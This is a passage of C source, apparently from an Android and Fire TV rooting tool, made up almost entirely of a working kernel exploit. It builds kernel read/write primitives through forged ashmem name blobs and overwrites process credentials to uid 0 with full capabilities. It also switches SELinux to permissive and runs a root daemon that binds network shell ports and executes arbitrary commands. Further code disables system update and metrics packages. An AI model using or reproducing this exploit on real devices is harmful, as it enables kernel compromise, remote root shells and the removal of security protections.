    bad("cannot reach root to open the menu, %s", strerror(errno));
    return 1;
}

static int root_client(int argc, char **argv) {
    int fd = root_connect();
    if (fd < 0)
        return 1;
    for (int i = 2; i < argc; i++) {
        if (i != 2)
            write(fd, " ", 1);
        write(fd, argv[i], strlen(argv[i]));
    }
    write(fd, "\n", 1);
    shutdown(fd, SHUT_WR);
    char buf[4096];
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        write(1, buf, (size_t)n);
    close(fd);
    return 0;
}

static int prepare_root_listener(void) {
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (s < 0 || bind(s, (struct sockaddr *)&sa, salen) < 0 || listen(s, 4) < 0) {
        bad("command socket setup failed, errno %d", errno);
        if (s >= 0)
            close(s);
        return 0;
    }
    root_listener = s;
    bind_listener = gl_shell_bind_listener(GL_BIND_SHELL_PORT);
    if (bind_listener < 0)
        bad("cannot bind port %d, errno %d", GL_BIND_SHELL_PORT, errno);
    if (g_is_amazon) {
        lm_listener = gl_shell_bind_listener(GL_LM_SHELL_PORT);
        if (lm_listener < 0)
            bad("cannot bind port %d, errno %d", GL_LM_SHELL_PORT, errno);
    }
    return 1;
}

static void close_root_listeners(void) {
    if (root_listener >= 0)
        close(root_listener);
    if (bind_listener >= 0)
        close(bind_listener);
    if (lm_listener >= 0)
        close(lm_listener);
}

static void root_server(void) {
    int s = root_listener;
    if (s < 0)
        _exit(111);
    for (;;) {
        while (waitpid(-1, NULL, WNOHANG) > 0)
            ;
        struct pollfd waiting[3];
        waiting[0].fd = s;
        waiting[1].fd = bind_listener;
        waiting[2].fd = lm_listener;
        for (unsigned i = 0; i < 3; i++) {
            waiting[i].events = POLLIN;
            waiting[i].revents = 0;
        }
        if (poll(waiting, 3, -1) <= 0)
            continue;
        for (unsigned i = 1; i < 3; i++) {
            if (!(waiting[i].revents & POLLIN))
                continue;
            int cs = accept(waiting[i].fd, NULL, NULL);
            if (cs < 0)
                continue;
            int raw = waiting[i].fd == lm_listener;
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                gl_shell_serve_socket(cs, raw, NULL);
                _exit(0);
            }
            close(cs);
        }
        if (!(waiting[0].revents & POLLIN))
            continue;
        int c = accept(s, NULL, NULL);
        if (c < 0)
            continue;
        char cmd[4096];
        int passed[3];
        unsigned passed_count = 0;
        long n = gl_shell_read_request(c, cmd, sizeof(cmd), passed, &passed_count);
        if (n <= 0) {
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_PATCH_REQUEST) {
            unsigned char reply = patch_client_credentials(c, cmd + 1) ? 0 : 1;
            write(c, &reply, 1);
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_RELAY_REQUEST) {
            struct winsize ws;
            int have_ws = n >= 1 + (long)sizeof(ws);
            if (have_ws)
                memcpy(&ws, cmd + 1, sizeof(ws));
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                gl_shell_serve_socket(c, 0, have_ws ? &ws : NULL);
                _exit(0);
            }
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_SHELL_REQUEST) {
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                _exit(gl_shell_serve(c, passed, passed_count) < 0 ? 1 : 0);
            }
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        if (cmd[0] == GL_COMMAND_REQUEST) {
            pid_t session = fork();
            if (session == 0) {
                close_root_listeners();
                _exit(gl_shell_serve_command(c, cmd + 1, passed, passed_count) < 0 ? 1 : 0);
            }
            for (unsigned i = 0; i < passed_count; i++)
                close(passed[i]);
            close(c);
            continue;
        }
        for (unsigned i = 0; i < passed_count; i++)
            close(passed[i]);
        pid_t p = fork();
        if (p == 0) {
            dup2(c, 0);
            dup2(c, 1);
            dup2(c, 2);
            close_root_listeners();
            close(c);
            gl_shell_become_root();
            execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
            _exit(127);
        }
        close(c);
        waitpid(p, NULL, 0);
    }
}

#include "gl_reclaim.h"

#if GL_KERNEL64
#include "gl_ion.h"
#define GL_ION_AVAILABLE 1
#else
#define GL_ION_AVAILABLE 0
#endif

static void blob_word(uint8_t *blob, unsigned object_off, gl_word value) {
    memcpy(blob + object_off - ASHMEM_NAME_PREFIX_LEN, &value, sizeof(value));
}

static int set_name_no_zeros(int fd, const uint8_t *blob, size_t len) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < len; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[len] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_name_zero_at(int fd, const uint8_t *blob, size_t pos) {
    char name[ASHMEM_NAME_LEN];
    memset(name, 'A', sizeof(name));
    for (size_t i = 0; i < pos; i++)
        name[i] = blob[i] ? (char)blob[i] : 1;
    name[pos] = 0;
    return ioctl(fd, ASHMEM_SET_NAME, name);
}

static int set_ashmem_blob(int fd, const uint8_t *blob, size_t len) {
    if (set_name_no_zeros(fd, blob, len)) {
        bad("ashmem_set_name failed at %zu bytes, errno %d", len, errno);
        return -1;
    }
    for (size_t i = len; i > 0; i--)
        if (!blob[i - 1] && set_name_zero_at(fd, blob, i - 1)) {
            bad("ashmem_set_name failed at zero %zu, errno %d", i - 1, errno);
            return -1;
        }
    return 0;
}

static void forge_unlocked_mutex(uint8_t *blob) {
    memset(blob + CFB_MUTEX - ASHMEM_NAME_PREFIX_LEN, 0, CFB_MUTEX_SIZE);
    blob_word(blob, CFB_MUTEX, 1);
}

static gl_word g_krw_pos;

static ssize_t kernel_zero_once(int fd, gl_word target, const void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_word(blob, CFB_PAGE, target - 1);
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || len + 1 >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *fault =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (fault == MAP_FAILED ||
        mprotect(fault + page_size, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        if (fault != MAP_FAILED)
            munmap(fault, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = fault + page_size - 1;
    memcpy(src + 1, data, len);
    errno = 0;
    ssize_t ret = write(fd, src, len + 1);
    int saved_errno = errno;
    munmap(fault, (size_t)page_size * 2);
    if (ret < 0 && saved_errno == EFAULT)
        return (ssize_t)len;
    errno = saved_errno;
    return ret;
}

static ssize_t kernel_read_once(int fd, gl_word target, void *data, size_t len) {
    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    unsigned cfb_nrf = g_profile.layout.configfs_needs_read_fill_off
                           ? g_profile.layout.configfs_needs_read_fill_off
                           : CFB_NEEDS_READ_FILL;
    blob_word(blob, CFB_PAGE, target - g_krw_pos);
    blob_word(blob, cfb_nrf, 0);
    blob[cfb_nrf + 4u - ASHMEM_NAME_PREFIX_LEN] = 0;
    blob[cfb_nrf + 5u - ASHMEM_NAME_PREFIX_LEN] = 0;
    if (set_ashmem_blob(fd, blob, sizeof(blob)))
        return -1;
    errno = 0;
    ssize_t ret = read(fd, data, len);
    if (ret > 0)
        g_krw_pos += (gl_word)ret;
    return ret;
}

static void store_le32(uint8_t *buffer, size_t off, uint32_t value) {
    memcpy(buffer + off, &value, sizeof(value));
}

static ssize_t kernel_write_data(int fd, gl_word target, const void *data, size_t len,
                                 size_t window) {
    uint8_t snapshot[KRW_WINDOW_MAX], outgoing[KRW_WINDOW_MAX], verify[KRW_WINDOW_MAX];

    if (!len || window > sizeof(snapshot) || len + 2u > window || (target & 3u)) {
        errno = EINVAL;
        return -1;
    }
    if (kernel_read_once(fd, target, snapshot, window) != (ssize_t)window) {
        bad("write 0x%llx failed, could not snapshot %zu bytes", GL_A(target), window);
        return -1;
    }

    size_t span = (len + 3u) & ~(size_t)3u;
    for (; span + 2u <= window; span += 4)
        if (!snapshot[span] && !snapshot[span + 1])
            break;
    if (span + 2u > window) {
        bad("write 0x%llx refused, no zero guard within %zu bytes", GL_A(target), window);
        errno = ENOSPC;
        return -1;
    }
    memcpy(outgoing, snapshot, span);
    memcpy(outgoing, data, len);

    long page_size = sysconf(_SC_PAGESIZE);
    if (page_size <= 0 || span >= (size_t)page_size) {
        errno = EINVAL;
        return -1;
    }
    uint8_t *guard =
        mmap(NULL, (size_t)page_size * 2, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (guard == MAP_FAILED)
        return -1;
    if (mprotect(guard, (size_t)page_size, PROT_READ | PROT_WRITE)) {
        munmap(guard, (size_t)page_size * 2);
        return -1;
    }
    uint8_t *src = guard + page_size - span;
    memcpy(src, outgoing, span);

    uint8_t blob[96];
    memset(blob, 0x41, sizeof(blob));
    forge_unlocked_mutex(blob);
    blob_word(blob, CFB_PAGE, target);
    if (set_ashmem_blob(fd, blob, sizeof(blob))) {
        munmap(guard, (size_t)page_size * 2);
        return -1;
    }

    errno = 0;
    ssize_t ret = write(fd, src, span + 1);
    int saved_errno = errno;
    munmap(guard, (size_t)page_size * 2);
    if (ret >= 0 || saved_errno != EFAULT) {
        bad("write 0x%llx returned %zd errno %d, wanted efault", GL_A(target), ret, saved_errno);
        errno = saved_errno;
        return -1;
    }

    if (kernel_read_once(fd, target, verify, window) != (ssize_t)window)
        return -1;
    if (memcmp(verify, data, len) || memcmp(verify + len, outgoing + len, span - len) ||
        verify[span] || verify[span + 1] ||
        memcmp(verify + span + 2, snapshot + span + 2, window - span - 2)) {
        bad("write 0x%llx does not read back, the target may be partly written", GL_A(target));
        errno = EIO;
        return -1;
    }
    return (ssize_t)len;
}

static int kernel_zero_credential_ids(int fd, gl_word cred) {
    uint8_t zeros[CRED_IDS_LEN] = {0};
    return kernel_zero_once(fd, cred + CRED_UID_OFF + 1, zeros, sizeof(zeros)) ==
           (ssize_t)sizeof(zeros);
}

static int kernel_read_u32(int fd, gl_word target, uint32_t *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_read_word(int fd, gl_word target, gl_word *value) {
    return kernel_read_once(fd, target, value, sizeof(*value)) == sizeof(*value);
}

static int kernel_ptr(gl_word p) {
    return (uint64_t)p >= GL_KPTR_LOW && (uint64_t)p < GL_KPTR_HIGH && !(p & 3u);
}

static int heap_ptr(gl_word p) {
    return (uint64_t)p >= GL_HEAP_LOW && (uint64_t)p < GL_HEAP_HIGH && !(p & (GL_WORD - 1u));
}

#if GL_KERNEL64
static void repair_fake_fops(int fd) {
    const unsigned slots[] = {
        FOPS_SLOT(fops_compat_ioctl_off, FOPS_COMPAT_IOCTL),
        FOPS_SLOT(fops_llseek_off, FOPS_LLSEEK),
    };
    for (unsigned i = 0; i < sizeof(slots) / sizeof(slots[0]); i++) {
        gl_word real = 0;
        if (!kernel_read_word(fd, ASHMEM_FOPS + slots[i], &real) || !kernel_ptr(real)) {
            bad("cannot read the real fops slot 0x%x", slots[i]);
            continue;
        }
        if (kernel_write_data(fd, g_fake_fops + slots[i], &real, sizeof(real), FOPS_WINDOW) ==
            (ssize_t)sizeof(real))
            info("fops slot 0x%x restored to 0x%llx", slots[i], GL_A(real));
        else
            bad("cannot restore fops slot 0x%x, 32 bit ashmem stays broken", slots[i]);
    }
}
#endif

static int validate_runtime_profile(int fd) {
    char comm[17] = {0};
    gl_word next = 0, previous = 0;
    if (kernel_read_once(fd, INIT_TASK + TASK_COMM_OFF, comm, 16) != 16 ||
        strncmp(comm, "swapper", 7)) {
        bad("profile anchor failed, init task comm is %s", comm);
        return 0;
    }
    if (!kernel_read_word(fd, INIT_TASK_TASKS, &next) ||
        !kernel_read_word(fd, INIT_TASK_TASKS + GL_WORD, &previous) || !kernel_ptr(next) ||
        !kernel_ptr(previous)) {
        bad("profile anchor failed, task list next 0x%llx previous 0x%llx", GL_A(next),
            GL_A(previous));
        return 0;
    }
    return 1;
}

static gl_word find_task_by_comm(int fd, const char *want, unsigned *matches) {
    gl_word found = 0, link = 0;
    *matches = 0;
    if (!kernel_read_word(fd, INIT_TASK_TASKS + GL_WORD, &link))
        return 0;

    for (unsigned count = 0; count < 4096; count++) {
        if (link == INIT_TASK_TASKS)
            break;
        if (!heap_ptr(link))
            break;
        gl_word task = link - TASK_TASKS_OFF;
        if (!heap_ptr(task))
            break;
        char comm[17] = {0};
        if (kernel_read_once(fd, task + TASK_COMM_OFF, comm, 16) != 16)
            break;
        if (!strncmp(comm, want, 16)) {
            if (!found)
                found = task;
            (*matches)++;
        }
        gl_word prev = 0;
        if (!kernel_read_word(fd, link + GL_WORD, &prev) || prev == link)
            break;
        link = prev;
    }
    return found;
}

static gl_word find_current_task(int fd) {
    char self_comm[17] = {0};
    unsigned matches = 0;
    prctl(PR_GET_NAME, self_comm, 0, 0, 0);
    return find_task_by_comm(fd, self_comm, &matches);
}

#define CRED_IDENTITY_WORDS (CRED_IDENTITY_LEN / 4u)
#define CRED_CAPS_WORD ((CRED_CAPS_OFF - CRED_UID_OFF) / 4u)

static int read_credential_identity(int fd, gl_word cred, uint32_t *identity) {
    return kernel_read_once(fd, cred + CRED_UID_OFF, identity, CRED_IDENTITY_LEN) ==
           (ssize_t)CRED_IDENTITY_LEN;
}

static int credential_layout_ok(const uint32_t *identity, uint32_t uid, uint32_t gid) {
    if (identity[0] != uid || identity[1] != gid || identity[4] != uid || identity[5] != gid)
        return 0;
    const uint32_t *caps = identity + CRED_CAPS_WORD;
    for (unsigned set = 0; set < CRED_CAP_SETS; set++)
        if (caps[set * 2 + 1] & ~CAP_FULL_HI)
            return 0;
    return 1;
}

static int install_root_credentials(int fd, gl_word cred) {
    uint8_t identity[CRED_IDENTITY_LEN];
    memset(identity, 0, sizeof(identity));
    for (unsigned set = 0; set < CRED_CAP_SETS; set++) {
        size_t off = CRED_CAPS_OFF - CRED_UID_OFF + set * 8u;
        store_le32(identity, off, CAP_FULL_LO);
        store_le32(identity, off + 4u, CAP_FULL_HI);
    }
    return kernel_write_data(fd, cred + CRED_UID_OFF, identity, sizeof(identity), CRED_WINDOW) ==
           (ssize_t)sizeof(identity);
}

static int set_selinux_permissive(int fd) {
    if (!kernel_ptr(SELINUX_ENFORCING)) {
        bad("profile has no selinux_enforcing address, selinux stays enforcing");
        return 0;
    }
    uint32_t before = 0xffffffffu;
    if (!kernel_read_u32(fd, SELINUX_ENFORCING, &before) || before > 1u) {
        bad("selinux_enforcing 0x%llx reads 0x%08x, not a flag", GL_A(SELINUX_ENFORCING), before);
        return 0;
    }
    if (before == 0) {
        good("selinux already permissive");
        return 1;
    }
    uint32_t permissive = 0;
    info("write 0 to 0x%llx", GL_A(SELINUX_ENFORCING));
    if (kernel_write_data(fd, SELINUX_ENFORCING, &permissive, sizeof(permissive),
                          SELINUX_WINDOW) != (ssize_t)sizeof(permissive)) {
        uint8_t zeros[3] = {0};
        if (kernel_zero_once(fd, SELINUX_ENFORCING + 1, zeros, sizeof(zeros)) !=
            (ssize_t)sizeof(zeros)) {
            bad("selinux write failed, it stays enforcing");
            return 0;
        }
    }
    uint32_t after = 0xffffffffu;
    kernel_read_u32(fd, SELINUX_ENFORCING, &after);
    if (after == 0)
        good("selinux permissive");
    else
        bad("selinux still enforcing");
    return after == 0;
}

static int patch_task_credentials(int fd, gl_word task, uint32_t uid, uint32_t gid) {
    gl_word real_cred = 0, cred = 0;
    if (!kernel_read_word(fd, task + TASK_REAL_CRED_OFF, &real_cred) ||
        !kernel_read_word(fd, task + TASK_CRED_OFF, &cred) || !kernel_ptr(real_cred) ||
        !kernel_ptr(cred))
        return 0;
    uint32_t identity[CRED_IDENTITY_WORDS] = {0};
    int identity_readable = read_credential_identity(fd, cred, identity);

    int full = 0;
    if (!identity_readable)
        bad("credentials unreadable at 0x%llx, zeroing the ids only", GL_A(cred));
    else if (!credential_layout_ok(identity, uid, gid))
        bad("credentials at 0x%llx do not match this task, zeroing the ids only", GL_A(cred));
    else
        full = install_root_credentials(fd, cred);

    if (!full && !kernel_zero_credential_ids(fd, cred))
        return 0;

    uint32_t ids[CRED_IDS_LEN / 4];
    if (kernel_read_once(fd, cred + CRED_UID_OFF, ids, sizeof(ids)) != (ssize_t)sizeof(ids))
        return 0;
    for (unsigned i = 0; i < sizeof(ids) / sizeof(ids[0]); i++)
        if (ids[i] != 0)
            return 0;

    if (full) {
        if (real_cred != cred && !install_root_credentials(fd, real_cred))
            bad("real_cred 0x%llx not patched, current_cred() is still root", GL_A(real_cred));
        good("uid 0 with all capabilities");
    } else {
        good("uid 0 without capabilities");
    }
    return 1;
}

static int patch_client_credentials(int client_fd, const char *comm) {
    struct ucred peer;
    socklen_t peer_len = sizeof(peer);
    if (g_krw_fd < 0 || !comm || !*comm)
        return 0;
    if (getsockopt(client_fd, SOL_SOCKET, SO_PEERCRED, &peer, &peer_len) ||
        peer_len != sizeof(peer) || peer.pid <= 0)
        return 0;

    char path[64], actual[32] = {0};
    snprintf(path, sizeof(path), "/proc/%d/comm", (int)peer.pid);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    ssize_t got = read(fd, actual, sizeof(actual) - 1);
    close(fd);
    if (got <= 0)
        return 0;
    while (got && (actual[got - 1] == '\n' || actual[got - 1] == '\r'))
        actual[--got] = 0;
    if (strncmp(actual, comm, 16))
        return 0;

    unsigned matches = 0;
    gl_word task = find_task_by_comm(g_krw_fd, actual, &matches);
    if (!task || matches != 1)
        return 0;
    return patch_task_credentials(g_krw_fd, task, peer.uid, peer.gid);
}

static int validate_ldisc_profile(char *error, size_t error_size) {
    if (GL_WORD != 4u) {
        snprintf(error, error_size, "tty-ldisc-callgadget-v1 is an arm32 path");
        return 0;
    }
    if (g_profile.exploit.kaslr) {
        snprintf(error, error_size, "tty-ldisc-callgadget-v1 requires exploit.kaslr=0");
        return 0;
    }
    const gl_word pointers[] = {
        (gl_word)g_profile.addr.init_task,           (gl_word)g_profile.addr.selinux_enforcing,
        (gl_word)g_profile.addr.tty_ldiscs,          (gl_word)g_profile.addr.ldisc_call_gadget,
        (gl_word)g_profile.addr.prepare_kernel_cred, (gl_word)g_profile.addr.commit_creds,
        (gl_word)g_profile.addr.write_scratch,       (gl_word)g_profile.addr.lock_anchor_base,
        (gl_word)g_profile.addr.zero_word_gadget,
    };
    for (unsigned i = 0; i < sizeof(pointers) / sizeof(pointers[0]); i++)
        if (!kernel_ptr(pointers[i])) {
            snprintf(error, error_size, "ldisc profile has invalid kernel address %llx",
                     GL_A(pointers[i]));
            return 0;
        }
    if (!g_profile.layout.waiter_size || g_profile.layout.waiter_size > 0x80u ||
        !g_profile.layout.mcast_copy_size || g_profile.layout.mcast_copy_size > 512u ||
        (uint64_t)g_profile.layout.mcast_waiter_off + g_profile.layout.waiter_size >
            g_profile.layout.mcast_copy_size) {
        snprintf(error, error_size, "ldisc profile has bad stamp geometry");
        return 0;
    }
    if (!g_profile.layout.lock_anchor_stride || (g_profile.layout.lock_anchor_stride & 3u) ||
        g_profile.layout.lock_anchor_bytes < g_profile.layout.lock_anchor_stride) {
        snprintf(error, error_size, "ldisc profile has bad lock anchor region");
        return 0;
    }
    if (!g_profile.layout.mm_obj_size || (g_profile.layout.mm_obj_size & 0x3fu) || !MM_OBJS ||
        (uint64_t)g_profile.layout.mm_obj_size * MM_OBJS > MM_SLAB_SIZE) {
        snprintf(error, error_size, "ldisc profile has bad mm_struct geometry");
        return 0;
    }
    const uint32_t offsets[] = {
        g_profile.layout.ldisc_num_off,   g_profile.layout.ldisc_ioctl_off, g_profile.layout.task_prio_off,
        g_profile.layout.task_flags_off,  g_profile.layout.task_pi_blocked_off,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] & 3u) {
            snprintf(error, error_size, "ldisc profile has a misaligned offset %08x", offsets[i]);
            return 0;
        }
    if (RECLAIM_FOPS_OFF + g_profile.layout.ldisc_ioctl_off + GL_WORD > RECLAIM_TASK_OFF ||
        RECLAIM_TASK_OFF + g_profile.layout.task_pi_blocked_off + 4u > MM_SLAB_SIZE) {
        snprintf(error, error_size, "ldisc profile offsets do not fit the reclaim page");
        return 0;
    }
    long cpus = sysconf(_SC_NPROCESSORS_CONF);
    if (cpus <= 0 || WAITER_CORE >= (uint32_t)cpus || CONSUMER_CORE >= (uint32_t)cpus ||
        WAITER_CORE == CONSUMER_CORE || CONSUMER_DELAY_US < 1000u ||
        CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "ldisc profile has invalid CPU or timing parameters");
        return 0;
    }
    return 1;
}

static int validate_stamp_profile(char *error, size_t error_size) {
    if (GL_WORD != 8u) {
        snprintf(error, error_size, "futex-stamp-cred-v1 is an arm64 path");
        return 0;
    }
    if (!g_profile.exploit.kaslr) {
        snprintf(error, error_size, "futex-stamp-cred-v1 requires exploit.kaslr=1");
        return 0;
    }
    const gl_word pointers[] = {
        (gl_word)g_profile.addr.init_task,          (gl_word)g_profile.addr.init_cred,
        (gl_word)g_profile.addr.selinux_enforcing,  (gl_word)g_profile.addr.bootid_data,
        (gl_word)g_profile.addr.scratch_base,       (gl_word)g_profile.addr.kernel_image_base,
    };
    for (unsigned i = 0; i < sizeof(pointers) / sizeof(pointers[0]); i++)
        if (!kernel_ptr(pointers[i])) {
            snprintf(error, error_size, "stamp profile has invalid kernel address %llx",
                     GL_A(pointers[i]));
            return 0;
        }
    if (!g_profile.layout.waiter_size || g_profile.layout.waiter_size > 0x80u ||
        !g_profile.layout.mcast_copy_size || g_profile.layout.mcast_copy_size > 512u ||
        (uint64_t)g_profile.layout.mcast_waiter_off + g_profile.layout.waiter_size >
            g_profile.layout.mcast_copy_size ||
        g_profile.layout.waiter_prio_off + 4u > g_profile.layout.waiter_size ||
        g_profile.layout.waiter_wake_state_off + 4u > g_profile.layout.waiter_size) {
        snprintf(error, error_size, "stamp profile has bad stamp geometry");
        return 0;
    }
    if (!g_profile.layout.lock_anchor_stride || (g_profile.layout.lock_anchor_stride & 7u)) {
        snprintf(error, error_size, "stamp profile has bad lock anchor stride");
        return 0;
    }
    const uint32_t offsets[] = {
        g_profile.layout.task_tasks_off, g_profile.layout.task_real_cred_off,
        g_profile.layout.task_cred_off,  g_profile.layout.task_comm_off,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (!offsets[i] || (offsets[i] & 7u)) {
            snprintf(error, error_size, "stamp profile has a bad struct offset %08x", offsets[i]);
            return 0;
        }
    if (g_profile.layout.task_real_cred_off + GL_WORD != g_profile.layout.task_cred_off) {
        snprintf(error, error_size, "stamp profile cred offsets are not adjacent");
        return 0;
    }
    long cpus = sysconf(_SC_NPROCESSORS_CONF);
    if (cpus <= 0 || WAITER_CORE >= (uint32_t)cpus || CONSUMER_CORE >= (uint32_t)cpus ||
        WAITER_CORE == CONSUMER_CORE || CONSUMER_DELAY_US < 1000u ||
        CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "stamp profile has invalid CPU or timing parameters");
        return 0;
    }
    return 1;
}

static int validate_loaded_profile(char *error, size_t error_size) {
    if (!strcmp(g_profile.exploit.path, "tty-ldisc-callgadget-v1"))
        return validate_ldisc_profile(error, error_size);
    if (!strcmp(g_profile.exploit.path, "futex-stamp-cred-v1"))
        return validate_stamp_profile(error, error_size);
    if (!strcmp(g_profile.exploit.path, "ion-phys-v1")) {
        if (!GL_ION_AVAILABLE) {
            snprintf(error, error_size, "ion-phys-v1 requires the arm64-kernel build");
            return 0;
        }
        if (g_profile.exploit.kaslr) {
            snprintf(error, error_size, "ion-phys-v1 requires exploit.kaslr=0");
            return 0;
        }
    } else if (strcmp(g_profile.exploit.path, "configfs-mm-reclaim-v1")) {
        snprintf(error, error_size, "unsupported exploit path: %s", g_profile.exploit.path);
        return 0;
    }
    const gl_word addresses[] = {
        INIT_TASK,          PI_TASK,       ASHMEM_FOPS,       ASHMEM_MISC_FOPS,
        ASHMEM_OPEN,        ASHMEM_RELEASE, ASHMEM_IOCTL,      ASHMEM_MMAP,
        CONFIGFS_READ_FILE, CONFIGFS_WRITE_FILE,
    };
    for (unsigned i = 0; i < sizeof(addresses) / sizeof(addresses[0]); i++)
        if (!kernel_ptr(addresses[i])) {
            snprintf(error, error_size, "profile contains invalid kernel address %llx",
                     GL_A(addresses[i]));
            return 0;
        }
    const uint32_t offsets[] = {
        TASK_TASKS_OFF,  TASK_REAL_CRED_OFF, TASK_CRED_OFF,  TASK_COMM_OFF,
        TSK_PRIO_SEED,   TSK_PI_ZERO_LO,     TSK_PI_ZERO_HI, TSK_PI_ANCHOR,
    };
    for (unsigned i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++)
        if (offsets[i] >= 0x2000u || (offsets[i] & 3u)) {
            snprintf(error, error_size, "profile contains invalid structure offset %08x",
                     offsets[i]);
            return 0;
        }
    long processor_count = sysconf(_SC_NPROCESSORS_CONF);
    if (processor_count <= 0 || WAITER_CORE >= (uint32_t)processor_count ||
        CONSUMER_CORE >= (uint32_t)processor_count || WAITER_CORE >= CPU_SETSIZE ||
        CONSUMER_CORE >= CPU_SETSIZE ||
        WAITER_CORE == CONSUMER_CORE || CONSUMER_DELAY_US < 1000u ||
        CONSUMER_DELAY_US > 1000000u) {
        snprintf(error, error_size, "profile contains invalid CPU or timing parameters");
        return 0;
    }
    const unsigned fake_task_room = MM_SLAB_SIZE - RECLAIM_TASK_OFF;
    if (PROFILE_THUMB > 1u || (PROFILE_THUMB && GL_WORD != 4u) || !TSK_PRIO_SEED ||
        TSK_PRIO_SEED + TSK_PRIO_SEED_WORDS * 4u > fake_task_room ||
        TSK_PI_ZERO_HI < TSK_PI_ZERO_LO || TSK_PI_ZERO_HI > fake_task_room ||
        (TSK_PI_ANCHOR && (TSK_PI_ANCHOR < TSK_PI_ZERO_LO ||
                           TSK_PI_ANCHOR + GL_WORD > TSK_PI_ZERO_HI))) {
        snprintf(error, error_size, "profile contains inconsistent task offsets");
        return 0;
    }
    if (TASK_REAL_CRED_OFF + GL_WORD != TASK_CRED_OFF ||
        TASK_CRED_OFF + GL_WORD != TASK_COMM_OFF ||
        !kernel_ptr(g_profile.addr.kernel_image_base) || !g_profile.analysis.kernel_size ||
        g_profile.analysis.kernel_similarity_ppm > 1000000u) {
        snprintf(error, error_size, "profile contains inconsistent layout metadata");
        return 0;
    }
    const gl_word image_addresses[] = {
        ASHMEM_FOPS,       ASHMEM_OPEN,          ASHMEM_RELEASE, ASHMEM_IOCTL,
        ASHMEM_MMAP,       CONFIGFS_READ_FILE,   CONFIGFS_WRITE_FILE,
    };
    for (unsigned i = 0; i < sizeof(image_addresses) / sizeof(image_addresses[0]); i++)
        if (image_addresses[i] < g_profile.addr.kernel_image_base ||
            image_addresses[i] - g_profile.addr.kernel_image_base >= g_profile.analysis.kernel_size) {
            snprintf(error, error_size, "profile address %llx is outside its kernel image",
                     GL_A(image_addresses[i]));
            return 0;
        }
    if (SELINUX_ENFORCING != 0 &&
        (!kernel_ptr(SELINUX_ENFORCING) ||
         SELINUX_ENFORCING - g_profile.addr.kernel_image_base < g_profile.analysis.kernel_size)) {
        snprintf(error, error_size, "profile selinux_enforcing %llx is not a .bss address",
                 GL_A(SELINUX_ENFORCING));
        return 0;
    }
    return 1;
}

static void usage(const char *program) {
    dprintf(2,
            "usage: %s [--no-shell]      root this device, then drop a root shell\n"
            "       %s --shell           another root shell from the running daemon\n"
            "       %s --client CMD...   run one command through the daemon\n"
            "       %s --menu            open the Fire TV utility menu, rooting first if needed\n"
            "       %s --check           report whether this device is supported\n"
            "       %s --profiles        list the compiled-in profiles\n",
            program, program, program, program, program, program);
}

struct ota_cmd {
    const char *action;
    const char *pkg;
};

static const struct ota_cmd OTA_TABLET[] = {
    {"disable", "com.amazon.device.software.ota"},
    {"disable", "com.amazon.kindle.otter.oobe.forced.ota"},
    {"disable", "com.amazon.adep"},
};

static const struct ota_cmd OTA_FIRETV[] = {
    {"disable", "com.amazon.device.software.ota"},
    {"clear", "com.amazon.device.software.ota"},
    {"disable", "com.amazon.device.software.ota.override"},
    {"disable-user", "com.amazon.sneakpeek"},
    {"disable", "com.amazon.client.metrics"},
    {"disable", "com.amazon.adep"},
};

static void set_shell_context(void) {
    static const char ctx[] = "u:r:shell:s0";
    int fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return;
    if (write(fd, ctx, sizeof(ctx) - 1) < 0) {
        char line[64];
        int len = snprintf(line, sizeof(line), "%s\n", ctx);
        if (len > 0) {
            lseek(fd, 0, SEEK_SET);
            (void)!write(fd, line, (size_t)len);
        }
    }
    close(fd);
}

static int run_as_root(const char *const *argv) {
    pid_t child = fork();
    if (child < 0)
        return 0;
    if (child == 0) {
        int dn = open("/dev/null", O_WRONLY);
        if (dn >= 0) {
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        setresgid(0, 0, 0);
        setresuid(0, 0, 0);
        set_shell_context();
